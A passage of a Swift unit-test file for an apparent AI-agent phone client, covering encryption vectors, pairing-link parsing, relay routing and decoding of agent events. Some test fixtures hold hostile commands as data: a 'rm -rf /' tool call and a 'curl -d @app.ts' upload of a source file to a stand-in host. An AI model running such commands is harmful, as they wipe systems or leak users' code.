import Foundation
import XCTest
@testable import NekkoProtocol

final class E2ETests: XCTestCase {
    struct Vector: Decodable {
        let secret, room, keyHex, relayAuth, ivHex, plaintext, sealed: String
    }

    /// The fixture was produced by WebCrypto (the agent's API), shared with Android.
    func vector() throws -> Vector {
        let url = try XCTUnwrap(Bundle.module.url(forResource: "e2e-vector", withExtension: "json", subdirectory: "Fixtures"))
        return try JSONDecoder().decode(Vector.self, from: Data(contentsOf: url))
    }

    func testDerivesTheRelayCredentialTheComputerDerives() throws {
        let v = try vector()
        XCTAssertEqual(E2E.relayAuth(secret: v.secret, room: v.room), v.relayAuth)
        XCTAssertNotEqual(E2E.relayAuth(secret: v.secret, room: "another-room"), v.relayAuth)
    }

    func testDerivesTheSameKeyAsWebCrypto() throws {
        let v = try vector()
        XCTAssertEqual(E2E.toHex(E2E.deriveKey(secret: v.secret, room: v.room)), v.keyHex)
    }

    func testSealsByteIdenticallyToWebCrypto() throws {
        let v = try vector()
        let key = try XCTUnwrap(E2E.fromHex(v.keyHex))
        XCTAssertEqual(try E2E.sealText(key: key, plaintext: v.plaintext, iv: E2E.fromHex(v.ivHex)), v.sealed)
        XCTAssertEqual(try E2E.openText(key: key, blob: v.sealed), v.plaintext)
    }

    func testRejectsAWrongKeyAndTampering() throws {
        let v = try vector()
        let key = try XCTUnwrap(E2E.fromHex(v.keyHex))
        XCTAssertThrowsError(try E2E.openText(key: E2E.randomBytes(32), blob: v.sealed))
        var bytes = try XCTUnwrap(Data(base64Encoded: v.sealed))
        bytes[20] ^= 0x01
        XCTAssertThrowsError(try E2E.openText(key: key, blob: bytes.base64EncodedString()))
        XCTAssertThrowsError(try E2E.openText(key: key, blob: "AAAA"))
        XCTAssertThrowsError(try E2E.sealText(key: Data(count: 16), plaintext: "x"))
    }

    func testRoundTripsJSONWithFreshIVs() throws {
        let key = E2E.randomBytes(32)
        let v: JSONValue = ["type": "req", "id": 3, "args": ["héllo ✓ 🐱", 1.5, true, nil]]
        let a = try E2E.seal(key: key, value: v)
        let b = try E2E.seal(key: key, value: v)
        XCTAssertNotEqual(a, b)
        XCTAssertEqual(try E2E.open(key: key, blob: a), v)
    }

    /// Pinned to the computer's golden (crates/nekko-remote/tests/golden/agent.json).
    func testActivityTagMatchesTheComputers() {
        XCTAssertEqual(E2E.activityTag("s1"), "7536af24f84b356f893a72f0def58cce")
        XCTAssertEqual(E2E.activityTag("s2"), "c999df987ff9835d74f4acf7bae0b592")
        // A fleet runner alert's tag, as `runner_tag` in crates/nekko-remote computes it.
        XCTAssertEqual(E2E.runnerTag("offline:o1/d2"), "2427d817a2aa3293201e92116978c72b")
        // The same vector as the relay's push.test.ts.
        XCTAssertEqual(E2E.finishedId(room: "Room-1"), "d23305248c71d638358c5cdd55e13c4a")
        XCTAssertEqual(E2E.needsYouId(room: "Room-1"), "bf6a961fbc726814cf60ff07926e2b4c")
    }

    func testHex() {
        XCTAssertEqual(E2E.toHex(Data([0, 1, 0xab, 0xff])), "0001abff")
        XCTAssertEqual(E2E.fromHex("0001ABff"), Data([0, 1, 0xab, 0xff]))
        XCTAssertNil(E2E.fromHex("abc"))
        XCTAssertNil(E2E.fromHex("zz"))
    }
}

final class JSONValueTests: XCTestCase {
    func testParsesAndSerializes() throws {
        let v = try JSONValue.parse(#"{"a":[1,2.5,"x\n\"y",true,null],"b":{"c":-7}}"#)
        XCTAssertEqual(v["a"]?.array?.count, 5)
        XCTAssertEqual(v["a"]?.array?[0], .int(1))
        XCTAssertEqual(v["a"]?.array?[1], .double(2.5))
        XCTAssertEqual(v["a"]?.array?[3], .bool(true))
        XCTAssertEqual(v["b"]?.long("c"), -7)
        XCTAssertEqual(v.serialized(), #"{"a":[1,2.5,"x\n\"y",true,null],"b":{"c":-7}}"#)
        XCTAssertEqual(try JSONValue.parse(v.serialized()), v)
        XCTAssertEqual(JSONValue.string("\u{01}").serialized(), "\"\\u0001\"")
    }

    func testJSNumbersReadAsIntegers() throws {
        XCTAssertEqual(try JSONValue.parse("1760000000000.0").int64, 1_760_000_000_000)
        XCTAssertEqual(JSONValue.double(3).serialized(), "3")
    }
}

final class PairingTests: XCTestCase {
    let room = "a1b2c3d4e5f60718"
    let key = "00112233445566778899aabbccddeeff"

    func testParsesTheSchemeTheWebFormAndABareQuery() {
        let forms = [
            "nekko-agent-pair:?relay=wss%3A%2F%2Frelay.example.com%2F&room=\(room)&key=\(key)&pair=abcd2345",
            "https://host.example.com/?relay=wss://relay.example.com&room=\(room)&key=\(key)&pair=ABCD2345#x",
            "  relay=wss://relay.example.com&room=\(room)&key=\(key)&pair=ABCD2345\n",
        ]
        for f in forms {
            XCTAssertEqual(Pairing.parse(f), PairingLink(relayUrl: "wss://relay.example.com", room: room, key: key, pair: "ABCD2345"), f)
        }
    }

    func testPairCodeIsOptionalAndFirstValueWins() {
        let l = Pairing.parse("relay=ws://studio.tail1234.ts.net:4400&room=\(room)&room=ffffffff&key=\(key)&pair=")
        XCTAssertEqual(l?.room, room)
        XCTAssertNil(l?.pair)
        XCTAssertEqual(l.map { Pairing.relayHost($0.relayUrl) }, "studio.tail1234.ts.net:4400")
    }

    func testRejectsMalformedLinks() {
        XCTAssertNil(Pairing.parse(""))
        XCTAssertNil(Pairing.parse("relay=https://x&room=\(room)&key=\(key)"))
        XCTAssertNil(Pairing.parse("relay=wss://x&room=xyz&key=\(key)"))
        XCTAssertNil(Pairing.parse("relay=wss://x&room=\(room)&key=short"))
        XCTAssertNil(Pairing.parse("relay=wss://x&room=\(room)"))
        XCTAssertNil(Pairing.parse("relay=wss://x&room=%ZZ&key=\(key)"))
    }

    func testPinsOnlyAWellFormedHostKey() {
        let good = String(repeating: "A", count: 87) + "="
        let parsed = { (host: String) in Pairing.parse("relay=wss://x&room=\(self.room)&key=\(self.key)&host=\(host)") }
        XCTAssertEqual(parsed(good)?.hostKey, good)
        XCTAssertNil(Pairing.parse("relay=wss://x&room=\(room)&key=\(key)")?.hostKey)
        for bad in [String(good.dropLast()), String(repeating: "A", count: 88), good + "=", "A" + good, "not-a-key"] {
            let link = parsed(bad)
            XCTAssertNotNil(link, "a bad key loses the key, not the link: \(bad)")
            XCTAssertNil(link?.hostKey, bad)
        }
    }

    func testNeverPrintsTheSecret() {
        let l = PairingLink(relayUrl: "wss://r", room: room, key: key, pair: "ABCD2345")
        XCTAssertFalse(String(describing: l).contains(key))
        XCTAssertFalse(String(describing: l).contains("ABCD2345"))
    }
}

final class RelayRouteTests: XCTestCase {
    func testClassifiesRoutes() {
        XCTAssertEqual(RelayRoute.of("ws://studio.tail1234.ts.net:4400"), .tailscale)
        XCTAssertEqual(RelayRoute.of("wss://studio.tail1234.ts.net"), .tailscale)
        XCTAssertEqual(RelayRoute.of("ws://100.101.102.103:4400"), .tailscale)
        XCTAssertEqual(RelayRoute.of("ws://100.128.0.1:4400"), .internet)
        XCTAssertEqual(RelayRoute.of("ws://[fd7a:115c:a1e0::1]:4400"), .tailscale)
        XCTAssertEqual(RelayRoute.of("ws://192.168.1.20:4400"), .lan)
        XCTAssertEqual(RelayRoute.of("ws://10.0.0.5:4400"), .lan)
        XCTAssertEqual(RelayRoute.of("ws://172.20.1.1:4400"), .lan)
        XCTAssertEqual(RelayRoute.of("ws://172.32.1.1:4400"), .internet)
        XCTAssertEqual(RelayRoute.of("ws://studio.local:4400"), .lan)
        XCTAssertEqual(RelayRoute.of("ws://[fe80::1]:4400"), .lan)
        XCTAssertEqual(RelayRoute.of("ws://localhost:4400"), .loopback)
        XCTAssertEqual(RelayRoute.of("ws://127.0.0.1:4400"), .loopback)
        XCTAssertEqual(RelayRoute.of("wss://relay.nekkoagent.com"), .internet)
        XCTAssertEqual(RelayRoute.of("wss://evil.ts.net.example.com"), .internet)
        // An "@" after the host is part of the path, not a user name.
        XCTAssertEqual(RelayRoute.of("ws://evil.example/@192.168.1.2"), .internet)
        XCTAssertEqual(RelayRoute.of("ws://evil.example?@192.168.1.2"), .internet)
        XCTAssertEqual(RelayRoute.of("ws://a@b@192.168.1.2:4400"), .lan)
    }

    func testOnlyEncryptedRelaysOnTheOpenInternet() {
        XCTAssertNil(RelayRoute.problem("wss://relay.nekkoagent.com", simulator: false))
        XCTAssertEqual(RelayRoute.problem("ws://relay.nekkoagent.com", simulator: false), .publicCleartext)
        XCTAssertEqual(RelayRoute.problem("ws://8.8.8.8:4400", simulator: false), .publicCleartext)
        XCTAssertNil(RelayRoute.problem("ws://studio.tail1234.ts.net:4400", simulator: false))
        XCTAssertNil(RelayRoute.problem("ws://192.168.1.20:4400", simulator: false))
        XCTAssertEqual(RelayRoute.problem("ws://localhost:4400", simulator: false), .loopback)
        XCTAssertNil(RelayRoute.problem("ws://localhost:4400", simulator: true))
    }

    func testDetectsATailnetAddress() {
        XCTAssertTrue(Tailnet.isConnected(addresses: ["127.0.0.1", "192.168.1.4", "100.88.1.2"]))
        XCTAssertFalse(Tailnet.isConnected(addresses: ["127.0.0.1", "192.168.1.4"]))
        XCTAssertFalse(Tailnet.deviceAddresses().isEmpty) // loopback at least
    }
}

final class WireTests: XCTestCase {
    /// The channels the phone calls are exactly the ones the computer lets a phone call.
    func testChannelsMatchTheComputersPhoneAllowList() throws {
        let file = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("packages/shared/src/phone-access.ts")
        guard let src = try? String(contentsOf: file, encoding: .utf8) else {
            throw XCTSkip("repository sources not available at \(file.path)")
        }
        let start = try XCTUnwrap(src.range(of: "export const PHONE_CHANNELS = ["))
        let end = try XCTUnwrap(src.range(of: "]", range: start.upperBound..<src.endIndex))
        // Line comments inside the list (`// Next up's own to-dos ...`) are not channels.
        let list = src[start.upperBound..<end.lowerBound]
            .split(separator: "\n").map { $0.components(separatedBy: "//")[0] }.joined(separator: "\n")
            .split(separator: ",").map { $0.trimmingCharacters(in: CharacterSet(charactersIn: " \n'\"")) }.filter { !$0.isEmpty }
        var expected = Set(list)
        // Service channels are composed in the backend policy rather than inlined.
        if expected.remove("...SERVICE_CHANNELS") != nil {
            let serviceFile = file.deletingLastPathComponent().appendingPathComponent("service-management.ts")
            let service = try String(contentsOf: serviceFile, encoding: .utf8)
            for name in ["SERVICE_READ_CHANNELS", "SERVICE_CHANGE_CHANNELS"] {
                let begin = try XCTUnwrap(service.range(of: "export const \(name) = ["))
                let end = try XCTUnwrap(service.range(of: "]", range: begin.upperBound..<service.endIndex))
                expected.formUnion(service[begin.upperBound..<end.lowerBound]
                    .split(separator: ",").map { $0.trimmingCharacters(in: CharacterSet(charactersIn: " \n'\"")) })
            }
        }
        // Changing automations is a class of its own, in its own file (#5832).
        for name in ["PHONE_AUTOMATION_CHANNELS", "PHONE_AUTOMATION_READ_CHANNELS"] where expected.remove("...\(name)") != nil {
            let automationsFile = file.deletingLastPathComponent().appendingPathComponent("phone-automations.ts")
            let automations = try String(contentsOf: automationsFile, encoding: .utf8)
            let begin = try XCTUnwrap(automations.range(of: "export const \(name): readonly string[] = ["))
            let end = try XCTUnwrap(automations.range(of: "]", range: begin.upperBound..<automations.endIndex))
            expected.formUnion(automations[begin.upperBound..<end.lowerBound]
                .split(separator: ",").map { $0.trimmingCharacters(in: CharacterSet(charactersIn: " \n'\"")) }.filter { !$0.isEmpty })
        }
        // The redo and version channels are the keys of the voice policy's `redoChannels`.
        if expected.remove("...PHONE_VOICE_REDO_CHANNELS") != nil {
            let voiceFile = file.deletingLastPathComponent().appendingPathComponent("phone-access-voice.ts")
            let voice = try String(contentsOf: voiceFile, encoding: .utf8)
            let begin = try XCTUnwrap(voice.range(of: "redoChannels: {"))
            let close = try XCTUnwrap(voice.range(of: "\n  },", range: begin.upperBound..<voice.endIndex))
            for line in voice[begin.upperBound..<close.lowerBound].split(separator: "\n") {
                if let q = line.firstIndex(of: "'"), let q2 = line[line.index(after: q)...].firstIndex(of: "'") {
                    expected.insert(String(line[line.index(after: q)..<q2]))
                }
            }
        }
        XCTAssertEqual(Set(Channels.all), expected)
    }

    func testDecodesAPhoneSession() throws {
        let raw = try JSONValue.parse("""
        {"id":"s1","title":"Fix it","providerId":"p","modelId":"m","workspaceId":"w","omittedMessages":12,
         "queue":["next",{"text":"then this","images":["data:"]}],"updatedAt":1760000000000,
         "messages":[
          {"id":"u1","role":"user","content":"hi","createdAt":1,"images":["a","b"]},
          {"id":"a1","role":"assistant","content":"Running it","toolCalls":[{"id":"t1","name":"bash","input":{"command":"ls -la"}}]},
          {"id":"r1","role":"tool","toolResult":{"toolCallId":"t1","output":"abc","isError":false,"truncated":true,"outputChars":9000,"omittedImages":2}},
          {"id":"u2","role":"user","content":"","skill":{"name":"review","input":"the diff"}}
         ]}
        """)
        let s = try XCTUnwrap(Session.from(raw))
        XCTAssertEqual(s.queue, ["next", "then this"])
        XCTAssertEqual(s.omittedMessages, 12)
        XCTAssertEqual(s.messages[0].imageCount, 2)
        XCTAssertEqual(s.messages[2].toolResult?.outputChars, 9000)
        let blocks = Transcript.fromMessages(s.messages)
        XCTAssertEqual(blocks.count, 4)
        guard case .tool(_, _, let label, .ok, let output?, let input) = blocks[2] else { return XCTFail("\(blocks[2])") }
        XCTAssertEqual(label, "Run ls -la")
        XCTAssertEqual(input["command"]?.string, "ls -la")
        XCTAssertEqual(output, "abc\n… (8997 more characters, on the computer)\n2 images, on the computer")
        XCTAssertEqual(Transcript.splitNotes(output).0, "abc")
        XCTAssertEqual(Transcript.splitNotes(output).1.count, 2)
        guard case .user(_, let text, _, _) = blocks[3] else { return XCTFail() }
        XCTAssertEqual(text, "/review the diff")
    }

    func testSummariesGroupLikeTheDesktopSidebar() throws {
        let raw = try JSONValue.parse("""
        [{"id":"a","title":"A","updatedAt":5},
         {"id":"b","title":"B","updatedAt":9,"workspaceId":"w1","order":2},
         {"id":"c","title":"C","updatedAt":3,"workspaceId":"w1","order":1},
         {"id":"d","title":"D","updatedAt":7,"workspaceId":"w1"},
         {"id":"e","title":"E","updatedAt":8,"workspaceId":"w1","archivedAt":100},
         {"id":"f","title":"F","updatedAt":9,"parentSessionId":"a"},
         {"id":"g","title":"G","updatedAt":1,"workspaceId":"gone"}]
        """)
        let list = SessionSummary.visible(raw)
        XCTAssertEqual(list.map(\.id), ["b", "e", "d", "a", "c", "g"])
        let groups = ChatGroup.of(list, folders: [WorkspaceFolder(id: "w1", name: "App"), WorkspaceFolder(id: "w2", name: "Empty")])
        XCTAssertEqual(groups.map(\.name), ["General", "App", "Empty"])
        XCTAssertEqual(groups[0].active.map(\.id), ["a", "g"])
        XCTAssertEqual(groups[1].active.map(\.id), ["b", "d", "c"], "newest first, whatever was dragged on the computer")
        XCTAssertEqual(groups[1].archived.map(\.id), ["e"])
        XCTAssertTrue(groups[2].active.isEmpty)
    }

    func testKeepsSecretsOutOfProjections() throws {
        let p = PublicProvider.list(try JSONValue.parse(#"[{"id":"o","kind":"openai","label":"OpenAI","enabled":true,"apiKey":"sk-x"}]"#))
        XCTAssertEqual(p, [PublicProvider(id: "o", kind: "openai", label: "OpenAI", enabled: true)])
        let settings = try JSONValue.parse(##"{"defaultProviderId":"o","defaultModelId":"m","favoriteModels":["o::m",3],"theme":"dark","accent":"#ff8800","themePreset":"Bad Preset","defaultChatMode":"yolo","voice":{"enabled":true}}"##)
        XCTAssertEqual(RemoteDefaults.from(settings), RemoteDefaults(defaultProviderId: "o", defaultModelId: "m", favoriteModels: ["o::m"]))
        XCTAssertEqual(Appearance.from(settings), Appearance(theme: .dark, preset: nil, accent: 0xff8800))
        let pc = PcSettings.from(settings)
        XCTAssertEqual(pc.effectiveMode, .yolo)
        XCTAssertTrue(pc.voiceEnabled)
        XCTAssertTrue(pc.known)
        XCTAssertEqual(PcSettings.patch(mode: .ask), ["defaultChatMode": "ask"])
        XCTAssertNil(pc.agentTone, "a computer that can't take a tone says none")
        XCTAssertEqual(PcSettings.from(["agentTone": "Concise"]).agentTone, "Concise")
        XCTAssertEqual(PcSettings.patch(tone: "Friendly"), ["agentTone": "Friendly"])
    }

    func testDecodesPhoneChanges() throws {
        let v = try JSONValue.parse(#"""
        {"files":[
          {"path":"…/src/main.ts","status":"modified","added":2,"removed":1,"hunks":[{"oldStart":2,"newStart":2,"lines":[" b","-e","+E","+j"," f"]}]},
          {"path":"new.txt","status":"added","added":1,"removed":0,"hunks":[]},
          {"path":".env","status":"modified","added":1,"removed":1,"hunks":[],"hidden":true},
          {"path":"blob.bin","status":"modified","added":1,"removed":1,"hunks":[],"binary":true},
          {"path":"big.txt","status":"modified","added":900,"removed":0,"hunks":[],"tooLarge":true,"lines":903},
          {"status":"added"}
        ],"omittedFiles":3}
        """#)
        let c = PhoneChanges.from(v)
        XCTAssertEqual(c.files.map(\.path), ["…/src/main.ts", "new.txt", ".env", "blob.bin", "big.txt"])
        XCTAssertEqual(c.omittedFiles, 3)
        XCTAssertEqual(c.linesAdded, 905)
        XCTAssertTrue(c.files[1].added)
        XCTAssertEqual(c.files.map(\.shown), [.diff, .diff, .hidden, .binary, .tooLarge(lines: 903)])
        let lines = c.files[0].hunks[0].lines
        XCTAssertEqual(lines.map(\.kind), [.same, .removed, .added, .added, .same])
        XCTAssertEqual(lines.map(\.number), [2, 3, 3, 4, 5])
        XCTAssertEqual(lines[2].text, "E")
        XCTAssertEqual(PhoneChanges.from(nil), PhoneChanges(files: [], omittedFiles: 0))
        XCTAssertEqual(PhoneChanges.quote(c.files[0], hunk: c.files[0].hunks[0]), "About `…/src/main.ts` lines 3–4:\n```diff\n-e\n+E\n+j\n```\n\n")
        let big = PhoneChanges.Hunk(oldStart: 1, newStart: 1, raw: (1...20).map { "+l\($0)" })
        XCTAssertTrue(PhoneChanges.quote(c.files[0], hunk: big).contains("+l12\n… 8 more\n```"))
        XCTAssertEqual(PhoneChanges.quote(c.files[1]), "About `new.txt` (new, +1 −0):\n\n")
        XCTAssertTrue(PcSettings.from(try JSONValue.parse(#"{"phoneChanges":true}"#)).phoneChanges)
        XCTAssertFalse(PcSettings.from(try JSONValue.parse(#"{"phoneChanges":"yes"}"#)).phoneChanges)
    }

    func testDecodesEventsAndPending() throws {
        let ev = try JSONValue.parse(#"{"type":"tool_approval_required","sessionId":"s","call":{"id":"t","name":"bash","input":{"command":"rm -rf /"}},"reason":"Deletes files","severity":"high"}"#)
        guard case .approvalRequired("s", let a)? = AgentEvent.from(ev) else { return XCTFail() }
        XCTAssertEqual(a.severity, .high)
        XCTAssertEqual(AgentEvent.from(try JSONValue.parse(#"{"type":"brand_new","sessionId":"s"}"#)), .other(sessionId: "s", type: "brand_new"))
        XCTAssertNil(AgentEvent.from(try JSONValue.parse(#"{"type":"text"}"#)))
        let pending = PendingInput.map(try JSONValue.parse("""
        {"s1":{"question":{"callId":"q","askedAt":5,"questions":[{"id":"x","header":"H","question":"Which?","multiSelect":true,"options":[{"label":"A"},{"label":"B","description":"b"}]}]}},
         "s2":{"approval":{"call":{"id":"t","name":"write_file","input":{"path":"a.txt"}},"reason":"r","severity":"medium"}}}
        """))
        XCTAssertEqual(pending["s1"]?.question?.questions.first?.options.count, 2)
        XCTAssertEqual(pending["s2"]?.approval?.severity, .medium)
        XCTAssertEqual(AskAnswer(questionId: "x", labels: ["A"], note: "  ").json, ["questionId": "x", "labels": ["A"]])
    }

    func testBuildsSendAndQueueArgumentsWithinThePhoneKeys() {
        let skill = SkillSummary(name: "review")
        let send = sendOptions(sessionId: "s", providerId: "p", modelId: "m", text: "go", skill: skill, images: ["data:image/jpeg;base64,AA"])
        let allowed: Set<String> = ["images", "modelId", "providerId", "regenerate", "resume", "sessionId", "skill", "text"]
        XCTAssertTrue(Set(send.object!.keys).isSubset(of: allowed))
        XCTAssertEqual(send["skill"], ["name": "review", "input": "go"])
        XCTAssertEqual(queuePrompt(text: "later"), "later")
        XCTAssertEqual(queuePrompt(text: "later", skill: skill)["skill"]?.str("name"), "review")
    }
}

final class TranscriptTests: XCTestCase {
    func call(_ id: String, _ name: String = "bash", _ input: [String: JSONValue] = ["command": "ls"]) -> ToolCall {
        ToolCall(id: id, name: name, input: input)
    }

    func testFoldsAStreamedTurn() {
        var t = LiveTurn(running: true, blocks: [.user(id: "p", text: "go", at: 1, images: 0)])
        t = Transcript.apply(t, .reasoning(sessionId: "s", delta: "think"))
        t = Transcript.apply(t, .text(sessionId: "s", delta: "Hel"))
        t = Transcript.apply(t, .text(sessionId: "s", delta: "lo"))
        t = Transcript.apply(t, .toolCall(sessionId: "s", call: call("t1")))
        t = Transcript.apply(t, .approvalRequired(sessionId: "s", approval: Approval(call: call("t1"), reason: "r", severity: .low)))
        XCTAssertNotNil(t.approval)
        t = Transcript.apply(t, .toolResult(sessionId: "s", result: ToolResult(toolCallId: "t1", output: "ok", isError: false, outputChars: nil, omittedImages: 0)))
        XCTAssertNil(t.approval)
        t = Transcript.apply(t, .text(sessionId: "s", delta: "Done"))
        t = Transcript.apply(t, .usage(sessionId: "s", outputTokens: 100, outputMs: 2000))
        t = Transcript.apply(t, .done(sessionId: "s", messageId: "m"))
        XCTAssertFalse(t.running)
        XCTAssertEqual(t.rate, 50)
        XCTAssertEqual(t.blocks.count, 4)
        guard case .assistant(_, "Hello", "think", false, _) = t.blocks[1] else { return XCTFail("\(t.blocks[1])") }
        guard case .tool("t1", _, "Run ls", .ok, "ok", _) = t.blocks[2] else { return XCTFail("\(t.blocks[2])") }
        guard case .assistant(_, "Done", nil, false, _) = t.blocks[3] else { return XCTFail("\(t.blocks[3])") }
    }

    func testRetryDropsRegeneratedTextAndStopIsNotAnError() {
        var t = LiveTurn(running: true, blocks: [.user(id: "p", text: "go", at: 1, images: 0)])
        t = Transcript.apply(t, .text(sessionId: "s", delta: "partial"))
        t = Transcript.apply(t, .retry(sessionId: "s"))
        XCTAssertEqual(t.blocks.count, 1)
        t = Transcript.apply(t, .error(sessionId: "s", message: "Stopped"))
        XCTAssertNil(t.error)
        XCTAssertEqual(Transcript.apply(t, .error(sessionId: "s", message: "rate limited")).error, "rate limited")
    }

    func testClaudeCodeCompactionDecodesAndHoldsTheStatusUntilItEnds() throws {
        let ev = { (json: String) in AgentEvent.from(try JSONValue.parse(json)) }
        XCTAssertEqual(try ev(#"{"type":"claude_code_compacting","sessionId":"s","state":"running"}"#),
                       .claudeCodeCompacting(sessionId: "s", state: .running, error: nil))
        XCTAssertEqual(try ev(#"{"type":"claude_code_compacting","sessionId":"s","state":"failed","error":"Too long"}"#),
                       .claudeCodeCompacting(sessionId: "s", state: .failed, error: "Too long"))
        // An unknown state is not a compaction at all.
        XCTAssertNil(try ev(#"{"type":"claude_code_compacting","sessionId":"s","state":"paused"}"#))

        // Before the first call it opens the live run; it holds the status until it ends.
        var t = Transcript.apply(LiveTurn(), .claudeCodeCompacting(sessionId: "s", state: .running, error: nil))
        XCTAssertTrue(t.running)
        XCTAssertTrue(t.compacting)
        XCTAssertEqual(ActivityTracker.next([:], .claudeCodeCompacting(sessionId: "s", state: .running, error: nil)), ["s": .running])
        t = Transcript.apply(t, .claudeCodeCompacting(sessionId: "s", state: .done, error: nil))
        XCTAssertFalse(t.compacting)
        XCTAssertNil(t.compactionError)
        XCTAssertTrue(t.running, "the turn carries on after the compaction")

        // A failure keeps its reason, or a plain one when Claude Code gave none.
        t = Transcript.apply(t, .claudeCodeCompacting(sessionId: "s", state: .running, error: nil))
        t = Transcript.apply(t, .claudeCodeCompacting(sessionId: "s", state: .failed, error: "Too long"))
        XCTAssertFalse(t.compacting)
        XCTAssertEqual(t.compactionError, "Too long")
        XCTAssertEqual(Transcript.apply(LiveTurn(), .claudeCodeCompacting(sessionId: "s", state: .failed, error: nil)).compactionError,
                       "Claude Code could not compact the conversation.")
        // The end of the turn ends a compaction that never reported its end.
        t = Transcript.apply(t, .claudeCodeCompacting(sessionId: "s", state: .running, error: nil))
        XCTAssertFalse(Transcript.apply(t, .done(sessionId: "s", messageId: nil)).compacting)
        XCTAssertFalse(Transcript.apply(t, .error(sessionId: "s", message: "Stopped")).compacting)
    }

    func testMergesLiveIntoSavedWithoutDuplicates() {
        let saved: [Block] = [
            .user(id: "u0", text: "earlier", at: 0, images: 0),
            .assistant(id: "a0", text: "Same words", reasoning: nil, streaming: false, interrupted: false),
            .user(id: "u1", text: "go", at: 1, images: 0),
            .tool(id: "t1", name: "bash", label: "Run ls", status: .ok, output: nil, input: [:]),
        ]
        let live: [Block] = [
            .user(id: "p", text: " go ", at: 1, images: 0),
            .tool(id: "t1", name: "bash", label: "Run ls", status: .ok, output: "files", input: [:]),
            .assistant(id: "l", text: "Same words", reasoning: nil, streaming: true, interrupted: false),
        ]
        let merged = Transcript.mergeLive(saved: saved, live: live)
        XCTAssertEqual(merged.map(\.id), ["u0", "a0", "u1", "t1", "l"])
        guard case .tool(_, _, _, _, "files", _) = merged[3] else { return XCTFail() }
        // A prompt the saved transcript doesn't hold yet is appended whole.
        XCTAssertEqual(Transcript.mergeLive(saved: Array(saved.prefix(2)), live: live).count, 5)
    }

    func testToolLabelsAndActivity() {
        XCTAssertEqual(Transcript.toolLabel(call("1", "read_file", ["path": "src/a.ts"])), "Read src/a.ts")
        XCTAssertEqual(Transcript.toolLabel(call("1", "custom_tool", [:])), "custom tool")
        XCTAssertEqual(Transcript.toolLabel(call("1", "bash", ["command": "echo   a\n b"])), "Run echo a b")
        // A call waiting on an approval: the verb alone, as the computer's card has it.
        XCTAssertEqual(Transcript.toolVerb(call("1", "bash", ["command": "curl -d @app.ts x"])), "Run")
        XCTAssertEqual(Transcript.toolVerb(call("1", "fetch_url", ["url": "http://x.example/c?d=pineapple"])), "fetch url")
        var a: [String: Activity] = [:]
        a = ActivityTracker.next(a, .text(sessionId: "s", delta: "x"))
        XCTAssertEqual(a["s"], .running)
        a = ActivityTracker.next(a, .question(sessionId: "s", request: AskRequest(callId: "q", questions: [], askedAt: 0)))
        XCTAssertEqual(a["s"], .needsYou)
        a = ActivityTracker.next(a, .done(sessionId: "s", messageId: nil))
        XCTAssertNil(a["s"])
    }
}

/// The replies a phone gets beyond the chat, decoded from what the computer's
/// phone gate produced in the golden set (crates/nekko-remote/tests/golden/phone.json).
final class BeyondWireTests: XCTestCase {
    func golden() throws -> [JSONValue] {
        let file = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .appendingPathComponent("crates/nekko-remote/tests/golden/phone.json")
        guard let data = try? Data(contentsOf: file) else { throw XCTSkip("repository sources not available at \(file.path)") }
        return try XCTUnwrap(JSONValue.parse(data)["cases"]?.array)
    }

    func result(_ cases: [JSONValue], _ channel: String, _ first: JSONValue? = nil) throws -> JSONValue? {
        let c = try XCTUnwrap(cases.first { $0.str("channel") == channel && (first == nil || $0["args"]?.array?.first == first) && $0["error"] == nil })
        return c["result"]
    }

    func testDecodesWhatTheComputerSendsBeyondTheChat() throws {
        let cases = try golden()
        let tasks = AutomationTask.list(try result(cases, "tasks:list"))
        XCTAssertEqual(tasks.map(\.id), ["t1", "t2"])
        XCTAssertEqual(tasks[0].cadence, "Every day")
        XCTAssertEqual(tasks[0].lastResult?.count, 600, "cut on the computer")
        XCTAssertEqual(tasks[1].cadence, "Until it’s done")
        XCTAssertTrue(tasks[1].paused)

        let workflows = AutomationWorkflow.list(try result(cases, "workflows:list"))
        XCTAssertEqual(workflows.map(\.name), ["Review PRs", "Blank"])
        XCTAssertEqual(workflows[0].stepCount, 2)
        XCTAssertEqual(workflows[0].lastStatus, "failure")

        let prs = PullRequest.list(try result(cases, "pr:sessionList"))
        XCTAssertEqual(prs.map(\.summary), ["#12 Open · checks failing"])

        let usage = try XCTUnwrap(UsageSummary.from(try result(cases, "usage:summary")))
        XCTAssertEqual(usage.totalTokens, 1500)
        XCTAssertEqual(usage.models.map(\.model).first, "claude-opus-5.5")
        XCTAssertTrue(usage.models.contains { $0.model == "qwen3-32b.gguf" }, "a local model's path is cut to its file name")
        XCTAssertEqual(usage.days.count, 14)

        let limits = try XCTUnwrap(ProviderLimits.from(try result(cases, "limits:get", "claude")))
        XCTAssertEqual(limits.planType, "max")
        XCTAssertEqual(limits.windows.map(\.label), ["5 hours"])
        XCTAssertNil(ProviderLimits.from(try result(cases, "limits:get", "p1")))

        let settings = PcSettings.from(try result(cases, "settings:get"))
        XCTAssertEqual(settings.prompts.map(\.name), ["review"])
        XCTAssertTrue(settings.automationsPaused)

        let queued = try XCTUnwrap(Session.from(try result(cases, "session:get", "queued")))
        XCTAssertEqual(queued.queue, ["plain", "with photos", "/review now"])
        XCTAssertEqual(queued.queued.map(\.images), [0, 1, 0])

        let edited = try XCTUnwrap(try result(cases, "chat:editQueued"))
        XCTAssertEqual(QueuedPrompt.list(edited["queue"]).map(\.shown), ["sooner", "with a photo", "/review now"])
        XCTAssertEqual(try result(cases, "session:fork")?.str("id"), "s_fork")
    }
}

final class ActiveWatchSummaryTests: XCTestCase {
    func testMissingAndExplicitCounts() throws {
        for (field, expected): (String, Int64) in [("", 0), (",\"activeWatchCount\":0", 0), (",\"activeWatchCount\":2", 2)] {
            let summary = try XCTUnwrap(SessionSummary.from(JSONValue.parse("{\"id\":\"chat\"\(field)}")))
            XCTAssertEqual(summary.activeWatchCount, expected)
        }
    }

    func testBackgroundWatchersAreCountedApartAndTogether() throws {
        let both = try XCTUnwrap(SessionSummary.from(JSONValue.parse(#"{"id":"chat","activeWatchCount":2,"backgroundWatchCount":1}"#)))
        XCTAssertEqual([both.activeWatchCount, both.backgroundWatchCount, both.watching], [2, 1, 3])
        let older = try XCTUnwrap(SessionSummary.from(JSONValue.parse(#"{"id":"chat"}"#)))
